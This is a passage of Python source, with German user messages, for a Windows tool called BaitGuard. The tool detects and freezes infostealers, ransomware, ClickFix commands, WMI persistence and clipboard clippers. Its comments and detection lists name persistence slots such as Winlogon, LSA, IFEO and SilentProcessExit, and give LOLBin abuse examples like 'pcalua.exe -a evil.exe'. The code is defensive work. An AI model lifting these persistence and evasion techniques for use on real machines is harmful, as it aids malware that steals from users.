        elif ev["id"] == 10:
            if not live and self.planned_stop:
                return  # setup/update killed the old BaitGuard (clean_exit lives in the admin folder)
            if not int(ev["data"].get("GrantedAccess") or "0", 0) & DANGEROUS_PROC_ACCESS:
                return
            if str(ev["data"].get("TargetProcessId", self.own_pid)) != str(self.own_pid):
                return  # whoever starts a new BaitGuard.exe gets full rights on that child: normal, not an attack
            if in_system_dir(proc):
                return  # csrss, svchost (UAC service), lsass open every new process with full rights
            if classify(ev["process"], ev["pid"], self.own_pid) == "signed":
                return  # anti-cheat (Roblox, EAC) and overlays open all processes - no alarm
            if is_updater(ev["pid"], ev["process"]):
                return  # own updater kills the old version
            ev["object"] = "BaitGuard"
            self._act(ev, "versucht BaitGuard zu beenden/anzuhalten/zu manipulieren", live)
        elif ev["id"] == 1:
            cmd = ev["data"].get("CommandLine", "")
            if clickfix_match(ev["process"], ev["data"].get("ParentImage", ""), cmd) and self._once(("cmd", ev["pid"])):
                ev["object"] = cmd[:300]
                self._act(ev, "Verdaechtiger Befehl aus Ausfuehren-Dialog/Explorer (ClickFix?)", live)
        elif ev["id"] == 20:
            d = ev["data"]
            dest = d.get("Destination", "")
            target = command_target(dest)
            if (d.get("Type", "").lower() in ("command line", "script") and d.get("Operation", "").lower() == "created"
                    and not trusted_target(target)):
                self.report("WMI", f"Versteckter Autostart ueber WMI angelegt: {dest[:300]}")
                threading.Thread(target=lambda: defender_scan(target) and self.report(
                    target, "(WMI-Autostart) ist Schadsoftware - Defender hat sie entfernt"), daemon=True).start()
            else:
                self.report("WMI", f"Ereignis-Verbraucher {d.get('Operation', '')}: {d.get('Name', '')} "
                                   f"({d.get('Type', '')}) {dest[:200]}", alarm=False)
        elif ev["id"] == 22 and SETTINGS["guard_dns"]:
            domain = ev["data"].get("QueryName", "")
            dl = domain.lower().rstrip(".")
            # DNS alone is a weak signal (launchers/mods load from Discord CDN, paste services):
            # never freeze, only log Discord; "<unknown process>" can be a reused PID
            bad = (not proc.startswith("<") and not os.path.basename(proc).startswith("python")
                   and os.path.basename(proc) not in SCRIPT_HOSTS and not in_system_dir(proc)
                   and not any(dl == s or dl.endswith("." + s) for s in IP_LOOKUP + ("discord.com", "discordapp.com"))
                   and classify(ev["process"], ev["pid"], self.own_pid) == "freeze")
            if bad:
                if self._once(("dns", ev["pid"])):
                    self.report(f"{ev['process']} (PID {ev['pid']})", f"kontaktiert {domain} - typischer Versandweg "
                                "von Datendieben. NICHT eingefroren. Kennst du das Programm nicht: beenden und PC scannen")
            elif self._once(("dns", proc, dl)):
                log(f"Info: {ev['process']} (PID {ev['pid']}) fragt {domain} ab")

    def _ransom(self, ev, live):
        """Many documents deleted in a short time or newly created as "name.docx.xyz" -> freeze."""
        if not live or not SETTINGS["guard_ransom"]:
            return
        path = ev["data"].get("TargetFilename", "")
        if not ransom_hit(path, ev["id"]) or classify(ev["process"], ev["pid"], self.own_pid) != "freeze":
            return
        now = time.time()
        times = [t for t in self.ransom.get(ev["pid"], []) if now - t < RANSOM_WINDOW] + [now]
        self.ransom[ev["pid"]] = times
        if len(self.ransom) > 200:  # do not grow forever
            self.ransom = {k: v for k, v in self.ransom.items() if now - v[-1] < RANSOM_WINDOW}
        if len(times) >= RANSOM_LIMIT:
            self.ransom.pop(ev["pid"], None)
            ev["object"] = os.path.dirname(path)
            self._act(ev, f"veraendert/loescht viele Dateien in kurzer Zeit ({len(times)} in {RANSOM_WINDOW} s) "
                          "- Ransomware?", live)

    def _store_read(self, ev, store, live):
        """Read access to a real password/cookie store (not a bait)."""
        proc = ev["process"].lower()
        name = os.path.basename(proc)
        if name in SCRIPT_HOSTS:
            if classify(ev["process"], ev["pid"], self.own_pid) == "freeze" and self._once(("store", ev["pid"])):
                # do not freeze: could be your own script (bot, Claude Code)
                self.report(f"{name} (PID {ev['pid']})", f"liest echte Passwoerter/Cookies von {store} - NICHT "
                            "eingefroren (Skript-Programm). Warst du es nicht: Programm beenden und PC scannen")
            return
        # Windows services and installed programs (only admins write there) may; thieves run from the user folder
        # (signed loader + foreign DLL: signed only counts for its own program there; Fishstrap reads the Roblox cookie)
        decision = classify(ev["process"], ev["pid"], self.own_pid)
        local = os.environ.get("LOCALAPPDATA", "").lower()
        if (decision in ("ignore", "alert") or decision == "signed" and name in STORE_OWNERS.get(store, ())
                or in_system_dir(proc) or proc.startswith(ADMIN_PREFIXES) and (decision == "signed" or proc.startswith(WIN_PREFIX))
                or store == "Roblox" and proc in {os.path.join(local, "fishstrap", "fishstrap.exe"),
                                                  os.path.join(local, "bloxstrap", "bloxstrap.exe")}):
            if self._once(("storelog", proc, store, datetime.date.today())):
                log(f"Info: {ev['process']} liest {store} (erlaubt)")
            return
        if self._once(("store", ev["pid"])):
            self._act(ev, f"liest echte Passwoerter/Cookies von {store}", live)

    def _ps_block(self, ev, xml_text, live):
        """PowerShell script block (4104): long scripts come in parts, check only when complete."""
        d = ev["data"]
        bid, total = d.get("ScriptBlockId", ""), int(d.get("MessageTotal") or 1)
        text = d.get("ScriptBlockText", "")
        # shortcut: huge scripts (>100 parts) only partly checked, memory stays small
        if 1 < total <= 100:
            parts = self.ps_parts.setdefault(bid, {})
            parts[int(d.get("MessageNumber") or 1)] = text
            if len(self.ps_parts) > 50:
                self.ps_parts.pop(next(iter(self.ps_parts)))
            if len(parts) < total:
                return
            text = "".join(parts[k] for k in sorted(parts))
            self.ps_parts.pop(bid, None)
        if not ps_stealer_match(text):
            return
        m = re.search(r"<Execution ProcessID=['\"](\d+)", xml_text)
        pid = int(m.group(1)) if m else 0
        if not self._once(("ps", pid)):
            return
        exe = ""
        if live and pid:
            try:
                import psutil
                exe = psutil.Process(pid).exe()
            except Exception:
                pass
        ev.update(pid=pid, process=exe or "powershell.exe", object="PowerShell-Skript")
        if not pid:
            self.report("PowerShell-Skript", "stiehlt Passwoerter/Cookies und sendet sie ins Internet")
            return
        self._act(ev, "PowerShell-Skript stiehlt Passwoerter/Cookies und sendet sie ins Internet", live)

    def _once(self, key, ttl=None):
        """First time (or first time in ttl seconds) for this key?"""
        now = time.time()
        last = self.once.get(key)
        if last is not None and (ttl is None or now - last < ttl):
            return False
        if len(self.once) > 5000:  # do not grow forever
            self.once = {}
        self.once[key] = now
        return True

    @staticmethod
    def _block_net(pid, exe):
        if block_internet(exe):
            FW_BLOCKED[pid] = exe
        else:
            log(f"Internet-Sperre fuer {exe} fehlgeschlagen")

    def _act(self, ev, what, live):
        decision = classify(ev["process"], ev["pid"], self.own_pid)
        if decision == "ignore":
            return
        if decision == "signed" and is_allowed(ev["process"]):  # only verified apps, never freezable ones
            if self._once(("allowed", ev["process"].lower(), what), ttl=3600):
                log(f"Info: {ev['process']} (PID {ev['pid']}) hat {ev['object']} {what} (immer erlaubt)")
            return
        ev["allowable"] = decision == "signed" and live
        now = datetime.datetime.now(datetime.timezone.utc)
        key = (ev["pid"], what)
        last = self.seen.get(key)
        if live and last and (now - last).total_seconds() < 10:
            return  # a program usually accesses several times: report only once
        self.seen[key] = now
        if len(self.seen) > 1000:  # do not grow forever
            self.seen = {k: v for k, v in self.seen.items() if (now - v).total_seconds() < 60}
        if not live:
            action = "nachgemeldet (BaitGuard lief nicht)"
        elif decision == "freeze" and SETTINGS["reaction"] == "warn":
            action = "nur gewarnt (Einstellung)"
        elif decision == "freeze" and SETTINGS["reaction"] == "kill":
            starters = droppers(ev["pid"], self.own_pid)  # before killing: afterwards the parent can no longer be read
            DROPPERS[ev["pid"]] = [d for d, _ in starters]
            kill_tree(ev["pid"])
            action = "BEENDET" + "".join(f" + Starter beendet: {os.path.basename(x)}" for _, x in starters)
            for exe in [ev["process"]] + [x for _, x in starters]:
                threading.Thread(target=after_kill, args=(self, exe), daemon=True).start()
        elif decision == "freeze":
            action = freeze(ev["pid"])
            if action == "EINGEFROREN" and SETTINGS["block_internet"] and fw_blockable(ev["process"]):
                # netsh needs ~0.3 s: in the background, otherwise with many attackers each waits for the previous one
                threading.Thread(target=self._block_net, args=(ev["pid"], ev["process"]), daemon=True).start()
                action += " + Internet gesperrt"
            if action.startswith("EINGEFROREN"):
                threading.Thread(target=scan_offender, args=(self, ev["pid"], ev["process"]), daemon=True).start()
                for d, exe in droppers(ev["pid"], self.own_pid):
                    if freeze(d) == "EINGEFROREN":
                        DROPPERS.setdefault(ev["pid"], []).append(d)
                        action += f" + Starter eingefroren: {os.path.basename(exe)}"
                        log(f"Starter von PID {ev['pid']} mit eingefroren: {exe} (PID {d})")
                        threading.Thread(target=scan_offender, args=(self, d, exe), daemon=True).start()
        elif os.path.basename(ev["process"].lower()) == "explorer.exe" and ev["mask"] & READ_DATA:
            # Explorer itself does not read file contents -> probably injected code.
            # Freezing would cripple the desktop; a restart throws the foreign code out.
            threading.Thread(target=restart_explorer, args=(ev["pid"],), daemon=True).start()
            action = "Explorer neu gestartet (Fremdcode entfernt)"
        elif decision == "signed":
            action = "nur gewarnt (verifizierte App)"
        else:
            action = "nur gewarnt (Systemprozess)"
        reaction = (now - ev["time"]).total_seconds() if live and ev["time"] else None
        ev.update(what=what, action=action, reaction=reaction, frozen=action.startswith("EINGEFROREN"))
        log(f"{action}: {ev['process']} (PID {ev['pid']}) hat {ev['object']} {what}"
            + (f" - Reaktion {reaction:.2f} s" if reaction is not None else ""))
        self.q.put(ev)
        if live and ev["time"]:
            try:
                mark_seen(ev["time"])  # otherwise a restart shortly after reports the same access again
            except OSError:
                pass

    def report(self, obj, what, alarm=True):
        """Message without a freezable process. alarm=False: info only (shield stays green)."""
        if not alarm and not SETTINGS["log_info"]:
            return
        log(f"{'MANIPULATION' if alarm else 'INFO'}: {obj} {what}")
        self.q.put({"object": obj, "what": what, "process": "", "pid": 0,
                    "action": "Manipulation" if alarm else "Info", "reaction": None, "frozen": False,
                    "alarm": alarm})


def own_audit_change(t):
    """Does a 4719 (audit changed) come from BaitGuard itself? Time window around our own set."""
    return t is not None and any(-5 <= (t - c).total_seconds() <= 60 for c in OWN_AUDIT_CHANGES)


def defender_problem(ev):
    """Defender event -> warning text, or None if harmless."""
    d, i = ev["data"], ev["id"]
    threat, where = d.get("Threat Name") or "?", d.get("Path") or "?"
    if i == 1116:
        return f"hat Schadsoftware gefunden: {threat} in {where}"
    if i in (1118, 1119):
        return f"konnte {threat} in {where} NICHT entfernen - PC neu starten und Offline-Scan"
    if i == 1015:
        return f"hat verdaechtiges Verhalten erkannt: {threat} in {where}"
    if i == 1117:
        return f"hat Schadsoftware entfernt/blockiert: {threat} in {where}"
    if i == 1121:
        return f"hat eine verdaechtige Aktion blockiert (Angriffsflaechen-Regel): {where}"
    if i == 5001:
        return "Echtzeitschutz wurde AUSGESCHALTET (wenn du es nicht warst: Angriff!)"
    if i in (5010, 5012):
        return "Virensuche wurde ausgeschaltet"
    if i == 5013:
        return "Manipulationsschutz hat einen Versuch blockiert, Defender abzuschalten"
    if i == 5007:
        new = d.get("New Value") or ""
        marker = "\\Exclusions\\"
        if marker.lower() in new.lower():
            where = new[new.lower().index(marker.lower()) + len(marker):]
            return f"neue Ausnahme - dort sucht Defender nicht mehr nach Viren: {where}"
        if re.search(r"\\disable\w* = 0x1\b", new, re.I):
            return f"Schutzfunktion abgeschaltet: {new}"
    return None


def defender_scan(path=None):
    """Scan a file (without path: quick scan of the PC) with Defender. Defender quarantines
    findings. True = malware found, False = clean, None = not possible."""
    if path is not None:  # never leave relative names to the working folder (BaitGuard runs in System32)
        path = next((c for c in target_candidates(path) if os.path.isfile(c)), None)
        if path is None:
            return None
    if not os.path.isfile(MPCMDRUN):
        return None
    args = ["-Scan", "-ScanType", "3", "-File", path] if path else ["-Scan", "-ScanType", "1"]
    try:
        r = subprocess.run([MPCMDRUN] + args, capture_output=True, timeout=120 if path else 3600,
                           creationflags=subprocess.CREATE_NO_WINDOW)
    except (OSError, subprocess.TimeoutExpired):
        return None
    if b"CmdTool: Failed" in r.stdout + r.stderr:  # exit 2 also means "error" (e.g. file not found)
        return None
    return {0: False, 2: True}.get(r.returncode)


def scan_offender(watcher, pid, exe):
    """Let Defender scan a frozen program. Confirmed malware is killed."""
    if defender_scan(exe):
        try:
            kill_tree(pid)
        except Exception:
            pass
        watcher.report(f"{os.path.basename(exe)} (PID {pid})",
                       "von Defender als Schadsoftware bestaetigt - beendet und in Quarantaene")


def after_kill(watcher, exe):
    """Lock away a killed program and let Defender scan it."""
    try:
        dest = quarantine_file(exe)
    except OSError as e:
        dest = None
        log(f"Quarantaene fehlgeschlagen: {exe}: {e!r}")
    if defender_scan(dest or exe):
        watcher.report(os.path.basename(exe), "von Defender als Schadsoftware bestaetigt - beendet und in Quarantaene")


FW_PREFIX = "BaitGuard-Sperre "
FW_BLOCKED = {}  # pid -> exe, so that "That was me - resume" lifts the block again


def fw_blockable(exe):
    """The block applies to the whole program file and stays after killing: for PowerShell, Python, tar ...
    it would block every other script too. Those are only frozen (frozen sends nothing)."""
    return os.path.basename((exe or "").lower()) not in SCRIPT_HOSTS


def block_internet(exe):
    """Windows Firewall rule: this program may no longer send or receive anything
    (if it did grab something, it does not get out). Stays even after 'Kill'."""
    if not exe or not os.path.isfile(exe):
        return False
    unblock_internet(exe)  # no duplicate rules
    ok = True
    for direction in ("out", "in"):
        r = subprocess.run([sysexe("netsh.exe"), "advfirewall", "firewall", "add", "rule", f"name={FW_PREFIX}{exe}",
                            f"dir={direction}", "action=block", f"program={exe}", "enable=yes"],
                           capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
        ok = ok and r.returncode == 0
    return ok


def unblock_internet(exe=None):
    """Lift one block, or without exe all BaitGuard blocks."""
    if exe:
        subprocess.run([sysexe("netsh.exe"), "advfirewall", "firewall", "delete", "rule", f"name={FW_PREFIX}{exe}"],
                       capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
    else:
        powershell(f"Get-NetFirewallRule -DisplayName '{FW_PREFIX}*' -ErrorAction SilentlyContinue | Remove-NetFirewallRule",
                   ("NetSecurity",), capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)


def restart_explorer(pid):
    import psutil
    try:
        psutil.Process(pid).kill()
    except psutil.Error as e:
        log(f"Explorer-Neustart fehlgeschlagen: {e}")
        return
    time.sleep(4)  # Windows normally restarts Explorer by itself
    if not any((p.info["name"] or "").lower() == "explorer.exe" for p in psutil.process_iter(["name"])):
        # start without admin rights, otherwise the desktop would run with admin rights
        subprocess.Popen([sysexe("runas.exe"), "/trustlevel:0x20000", os.path.join(os.environ["SystemRoot"], "explorer.exe")],
                         creationflags=subprocess.CREATE_NO_WINDOW)


def _tree(pid):
    """Process + all child processes (malware often starts helpers that would otherwise keep running)."""
    import psutil
    p = psutil.Process(pid)
    return p, p.children(recursive=True)


def windows_host(exe):
    """Windows' own service/host (WmiPrvSE, svchost, taskhostw ...)? Never freeze as a launcher: a frozen
    WmiPrvSE crippled all of WMI (setup, task scheduler hung). Script hosts like cmd/powershell stay freezable."""
    win = os.path.normcase(os.environ.get("SystemRoot", "C:\\Windows")) + os.sep
    return os.path.normcase(exe).startswith(win) and os.path.basename(exe).lower() not in SCRIPT_HOSTS


def droppers(pid, own_pid, depth=8):
    """Who started the culprit? Otherwise loaders/droppers simply restart the malware. Returns the
    parent processes [(pid, exe)] as long as they are freezable themselves (unsigned/script). Explorer,
    system processes and verified apps (Steam, browsers ...) end the chain."""
    import psutil
    out = []
    try:
        p = psutil.Process(pid)
        for _ in range(depth):
            par = p.parent()
            if par is None or par.create_time() > p.create_time():  # PID reused: not the real parent
                break
            exe = par.exe()
            if windows_host(exe) or classify(exe, par.pid, own_pid) != "freeze":
                break
            out.append((par.pid, exe))
            p = par
    except psutil.Error:
        pass
    return out


def freeze(pid):
    import psutil
    try:
        p, kids = _tree(pid)
        if FROZEN.get(pid) == p.create_time():
            return "EINGEFROREN"  # already suspended: suspending twice would block "Resume"
        for c in kids:
            try:
                c.suspend()
            except psutil.Error:
                pass
        p.suspend()  # error here = not frozen, do not hide it
        FROZEN[pid] = p.create_time()
        FROZEN_THREADS[pid] = {t.id for t in p.threads()}
        return "EINGEFROREN"
    except psutil.NoSuchProcess:
        return "Programm war schon beendet"  # short access, program gone before we could suspend it
    except psutil.Error as e:
        return f"Einfrieren fehlgeschlagen: {e}"


def resume_tree(pid):
    import psutil
    for d in DROPPERS.pop(pid, []):
        resume_tree(d)
    FROZEN.pop(pid, None)  # remove first, otherwise the watchdog takes the thaw for an attack
    try:
        p, kids = _tree(pid)
    except psutil.NoSuchProcess:
        return  # already killed: nothing to thaw, the internet block is lifted anyway
    for c in [p] + kids:
        try:
            c.resume()
        except psutil.Error:
            pass


def kill_tree(pid):
    import psutil
    for d in DROPPERS.pop(pid, []):
        kill_tree(d)
    FROZEN.pop(pid, None)
    try:
        p, kids = _tree(pid)
    except psutil.NoSuchProcess:
        return  # already killed
    for c in kids + [p]:
        try:
            c.kill()
        except psutil.Error:
            pass


def frozen_watch(watcher):
    """Every second: if another process (e.g. a malware helper) thaws a frozen
    process, it is killed immediately. New threads (e.g. injected from outside) are
    suspended here; 4x per second so they run only briefly. Costs only while something is frozen."""
    import psutil
    while not STOPPING.is_set():
        time.sleep(0.25)
        for pid, ctime in list(FROZEN.items()):
            try:
                p = psutil.Process(pid)
                if p.create_time() != ctime:
                    FROZEN.pop(pid, None)
                elif p.status() != psutil.STATUS_STOPPED and pid in FROZEN and thawed(p, FROZEN_THREADS.get(pid, set())):
                    name = p.name()
                    kill_tree(pid)
                    watcher.report(f"{name} (PID {pid})", "wurde von aussen wieder aufgetaut - sofort beendet")
            except psutil.NoSuchProcess:
                FROZEN.pop(pid, None)
            except psutil.Error:
                pass


def thawed(p, original):
    """Was a thread that existed at freeze time resumed? Windows creates new threads itself
    (thread pool, ~30 s after freezing) - those are silently suspended too, that is not an attack."""
    k32 = ctypes.windll.kernel32
    resumed = False
    for t in p.threads():
        h = k32.OpenThread(0x0002, False, t.id)  # THREAD_SUSPEND_RESUME
        if not h:
            continue
        try:
            prev = k32.SuspendThread(h)
            if prev == 0 and t.id in original:
                resumed = True  # was running again: someone thawed it
            elif prev not in (0, 0xFFFFFFFF):
                k32.ResumeThread(h)  # was already suspended: reset the counter
            # prev == 0 for a new thread: stays suspended (counter 1 like all others)
        finally:
            k32.CloseHandle(h)
    return resumed


# ---------------------------------------------------------------- autostart watchdog
# Almost every malware registers itself somewhere to run again after a reboot.

RUN_KEYS = ("Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
            "Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run",
            "Software\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run",
            "Software\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\RunOnce")
TASKS_DIR = os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), "System32", "Tasks")
HOSTS = os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), "System32", "drivers", "etc", "hosts")
_TASK_CACHE = {}  # path -> (mtime, command)
# Places Windows itself fills with catalog-signed System32 files (otherwise false alarm after every update)
SYSTEM_SLOTS = ("\\Winlogon\\", "\\Control\\Lsa\\", "\\Windows\\AppInit_DLLs")


def system_slot(key, val):
    """Is a file in System32 enough here? Only HKLM (HKCU Winlogon is writable by anyone) and without arguments
    (otherwise a LOLBin like "pcalua.exe -a evil.exe" starts foreign code)."""
    return (key.startswith("HKLM\\") and any(s in key for s in SYSTEM_SLOTS)
            and command_target(val) == (val or "").strip().strip('"'))


def command_target(cmd):
    """Start command -> path of the started file (for scanning)."""
    cmd = os.path.expandvars(cmd or "").strip()
    if cmd.lower().startswith("\\??\\"):
        cmd = cmd[4:]
    if cmd.lower().startswith("\\systemroot\\"):
        cmd = os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), cmd[12:])
    if os.path.isfile(cmd):  # driver without extension, path with spaces (e.g. CPUID SDK of NZXT CAM)
        return cmd
    m = (re.match(r'"([^"]+)"', cmd)
         or re.match(r"(.+?\.(?:exe|dll|sys|bat|cmd|ps1|vbs|js|jse|wsf|hta|scr|com|lnk))\b", cmd, re.I))
    return m.group(1) if m else cmd.split(" ")[0]


def trusted_target(path, system_ok=False):
    """Autostart target validly signed and not a script program? (Drivers are often listed without a folder.)
    system_ok: a file in System32 & co. is enough (Winlogon/LSA files are catalog-signed, is_signed says no)."""
    if not path or os.path.basename(path).lower() in SCRIPT_HOSTS:
        return False
    return any(is_signed(c) or system_ok and os.path.isfile(c) and in_system_dir(c) for c in target_candidates(path))


def target_candidates(path):
    """Absolute candidates for an autostart target (drivers/LSA packages are often listed without a folder)."""
    sr = os.environ.get("SystemRoot", "C:\\Windows")
    return [c for c in (path, os.path.join(sr, path), os.path.join(sr, "System32", path),
                        os.path.join(sr, "System32", "drivers", path)) if os.path.isabs(c)]


def new_entries(base, cur):
    """Entries that are new or whose command has changed."""
    return {k: v for k, v in cur.items() if base.get(k) != v}


def _task_command(path):
    mtime = os.path.getmtime(path)
    hit = _TASK_CACHE.get(path)
    if hit and hit[0] == mtime:
        return hit[1]
    with open(path, "rb") as f:
        raw = f.read()
    text = raw.decode("utf-16", "ignore") if raw[:2] in (b"\xff\xfe", b"\xfe\xff") else raw.decode("utf-8", "ignore")
    cmd = " ".join(f"{a} {b}".strip() for a, b in
                   re.findall(r"<Command>(.*?)</Command>(?:\s*<Arguments>(.*?)</Arguments>)?", text, re.S))
    _TASK_CACHE[path] = (mtime, cmd)
    return cmd


def autostart_snapshot():
    """All places from which programs start automatically: name -> command."""
    import winreg
    snap = {}

    def values(hive, hname, sub, only=None, split=False):
        try:
            k = winreg.OpenKey(hive, sub)
        except OSError:
            return
        with k:
            i = 0
            while True:
                try:
                    name, val, _ = winreg.EnumValue(k, i)
                except OSError:
                    break
                i += 1
                if only is not None and name not in only:
                    continue
                if split:  # each target separately, otherwise "userinit.exe,C:\\evil.exe" hides behind the first one
                    for t in slot_entries(val):
                        snap[f"{hname}\\{sub}\\{name}\\{t}"] = t
                elif val not in ("", None):
                    snap[f"{hname}\\{sub}\\{name}"] = str(val)

    def subkeys(sub):
        try:
            k = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, sub)
        except OSError:
            return []
        with k:
            out, i = [], 0
            while True:
                try:
                    out.append(winreg.EnumKey(k, i))
                except OSError:
                    return out
                i += 1

    for hive, hname in ((winreg.HKEY_CURRENT_USER, "HKCU"), (winreg.HKEY_LOCAL_MACHINE, "HKLM")):
        for sub in RUN_KEYS:
            values(hive, hname, sub)
    for hive, hname in ((winreg.HKEY_CURRENT_USER, "HKCU"), (winreg.HKEY_LOCAL_MACHINE, "HKLM")):
        values(hive, hname, "Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", {"Shell", "Userinit"}, True)
    values(winreg.HKEY_LOCAL_MACHINE, "HKLM", "SYSTEM\\CurrentControlSet\\Control\\Lsa",  # loads DLLs into lsass
           {"Notification Packages", "Security Packages", "Authentication Packages"}, True)
    values(winreg.HKEY_LOCAL_MACHINE, "HKLM", "Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows",
           {"AppInit_DLLs"})
    for ifeo in ("Software\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options",
                 "Software\\WOW6432Node\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options"):
        for name in subkeys(ifeo):  # "Debugger" hijacks the start of a program
            values(winreg.HKEY_LOCAL_MACHINE, "HKLM", f"{ifeo}\\{name}", {"Debugger"})
    spe = "Software\\Microsoft\\Windows NT\\CurrentVersion\\SilentProcessExit"
    for name in subkeys(spe):  # starts a program as soon as another one exits
        values(winreg.HKEY_LOCAL_MACHINE, "HKLM", f"{spe}\\{name}", {"MonitorProcess"})
    svc = "SYSTEM\\CurrentControlSet\\Services"
    for name in subkeys(svc):
        values(winreg.HKEY_LOCAL_MACHINE, "HKLM", f"{svc}\\{name}", {"ImagePath"})
    for folder in (os.path.join(os.environ.get("APPDATA", ""), "Microsoft\\Windows\\Start Menu\\Programs\\Startup"),
                   os.path.join(os.environ.get("ProgramData", ""), "Microsoft\\Windows\\Start Menu\\Programs\\StartUp")):
        if os.path.isdir(folder):
            for name in os.listdir(folder):
                if name.lower() != "desktop.ini":
                    snap[f"Autostart-Ordner\\{name}"] = os.path.join(folder, name)
    for dirpath, _dirs, files in os.walk(TASKS_DIR):
        for name in files:
            path = os.path.join(dirpath, name)
            try:
                snap[f"Aufgabe {path[len(TASKS_DIR):]}"] = _task_command(path)
            except OSError:
                pass
    try:  # hosts file: redirects e.g. bank.de to a fake site
        with open(HOSTS, encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = " ".join(line.split("#")[0].split())
                if line:
                    snap[f"hosts-Datei: {line}"] = ""
    except OSError:
        pass
    snap.pop("Aufgabe \\BaitGuard", None)
    return snap


def _safe_thread(fn):
    try:
        fn()
    except Exception as e:  # extra watchdog: only log errors, the 30 s check keeps running
        log(f"{fn.__name__} fehlgeschlagen: {e!r}")


AUTOSTART_POKE = threading.Event()  # Windows reports a change: check right away instead of after 30 s


def autostart_notify():
    """Lets Windows wake it as soon as a Run key or startup folder changes. Otherwise
    malware could set the entry only at shutdown and delete it right after startup (between two checks)."""
    import win32api, win32con, win32event, win32file
    arm = []  # (handle, function to re-arm)
    for hive in (win32con.HKEY_CURRENT_USER, win32con.HKEY_LOCAL_MACHINE):
        for sub in RUN_KEYS:
            try:
                k = win32api.RegOpenKeyEx(hive, sub, 0, win32con.KEY_NOTIFY | win32con.KEY_WOW64_64KEY)
            except Exception:
                continue
            ev = win32event.CreateEvent(None, False, False, None)

            def rearm(k=k, ev=ev):
                win32api.RegNotifyChangeKeyValue(k, True, win32api.REG_NOTIFY_CHANGE_NAME | win32api.REG_NOTIFY_CHANGE_LAST_SET, ev, True)
            rearm()
            arm.append((ev, rearm, k))
    for folder in (os.path.join(os.environ.get("APPDATA", ""), "Microsoft\\Windows\\Start Menu\\Programs\\Startup"),
                   os.path.join(os.environ.get("ProgramData", ""), "Microsoft\\Windows\\Start Menu\\Programs\\StartUp")):
        if os.path.isdir(folder):
            h = win32file.FindFirstChangeNotification(folder, False, win32con.FILE_NOTIFY_CHANGE_FILE_NAME | win32con.FILE_NOTIFY_CHANGE_LAST_WRITE)
            arm.append((h, lambda h=h: win32file.FindNextChangeNotification(h), None))
    while arm and not STOPPING.is_set():
        r = win32event.WaitForMultipleObjects([a[0] for a in arm], False, 5000)
        if win32event.WAIT_OBJECT_0 <= r < win32event.WAIT_OBJECT_0 + len(arm):
            arm[r - win32event.WAIT_OBJECT_0][1]()
            AUTOSTART_POKE.set()


def autostart_loop(watcher):
    """Every 30 s: report new autostart entries and let Defender scan the started program."""
    base_file = os.path.join(APP_DIR, "autostart.json")
    try:
        with open(base_file, encoding="utf-8") as f:
            base = json.load(f)
    except (OSError, ValueError):
        base = None
    while not STOPPING.is_set():
        if not SETTINGS["guard_autostart"]:
            STOPPING.wait(30)
            continue
        try:
            cur = autostart_snapshot()
            if base is None:
                base = cur  # first run: remember the current state, report nothing
            else:
                new = new_entries(base, cur)
                if new:
                    base.update(new)
                    log("Neue Autostart-Eintraege: " + " | ".join(f"{k} = {v}" for k, v in new.items()))
                    # Games/drivers/updaters with a valid signature: log only. Alarm only for unsigned ones.
                    bad = {k: v for k, v in new.items()
                           if not trusted_target(command_target(v), system_slot(k, v))}
                    if bad:
                        lines = [f"{k} = {v}" if v else k for k, v in list(bad.items())[:6]]
                        more = f"\n... und {len(bad) - 6} weitere (siehe Protokoll)" if len(bad) > 6 else ""
                        watcher.report("Autostart", "neu eingetragen (startet bei jedem PC-Start):\n"
                                       + "\n".join(lines) + more + "\nNicht verifiziert. Hast du gerade nichts "
                                       "installiert, ist das verdaechtig. Defender prueft die Dateien.")
                    for k, v in new.items():
                        target = command_target(v)
                        if defender_scan(target):
                            watcher.report(target, f"(Autostart {k}) ist Schadsoftware - Defender hat sie entfernt")
            with open(base_file, "w", encoding="utf-8") as f:
                json.dump(base, f)
        except Exception as e:
            log(f"Autostart-Pruefung fehlgeschlagen: {e!r}")
        if AUTOSTART_POKE.wait(30):  # woken: wait briefly until e.g. an installer has finished writing
            STOPPING.wait(1)
        AUTOSTART_POKE.clear()


# ---------------------------------------------------------------- clipboard watchdog
# "Clipper": malware swaps a copied crypto address/IBAN in a flash for the thief's one.

ADDRESS_PATTERNS = (
    ("Bitcoin", r"bc1[02-9ac-hj-np-z]{11,71}|[13][a-km-zA-HJ-NP-Z1-9]{25,34}"),
    ("Ethereum", r"0x[0-9a-fA-F]{40}"),
    ("Tron", r"T[1-9A-HJ-NP-Za-km-z]{33}"),
    ("Litecoin", r"ltc1[02-9ac-hj-np-z]{11,71}|[LM][a-km-zA-HJ-NP-Z1-9]{26,33}"),
    ("Monero", r"[48][0-9AB][1-9A-HJ-NP-Za-km-z]{93}"),
    ("Solana", r"[1-9A-HJ-NP-Za-km-z]{32,44}"),
    ("IBAN", r"[A-Z]{2}\d{2}[A-Z0-9]{11,30}"),
)


def address_kind(text):
    t = (text or "").strip()
    if len(t) > 130:
        return None
    for kind, pattern in ADDRESS_PATTERNS:
        if re.fullmatch(pattern, t.replace(" ", "") if kind == "IBAN" else t):
            return kind
    return None


def clipper_swap(old, new, seconds, user_input=True):
    """Was an address replaced by another of the same kind - immediately (1.5 s) or without the user
    using keyboard/mouse in between (up to 60 s)? Without input only a program can have copied;
    a thief who simply waits 2 s would otherwise go unnoticed."""
    kind = address_kind(old)
    if (kind and (seconds <= 1.5 or not user_input and seconds <= 60) and address_kind(new) == kind
            and old.strip() != new.strip()):
        return kind
    return None


def _clip_text():
    import win32clipboard
    for _ in range(20):
        try:
            win32clipboard.OpenClipboard()
        except Exception:
            time.sleep(0.005)
            continue
        try:
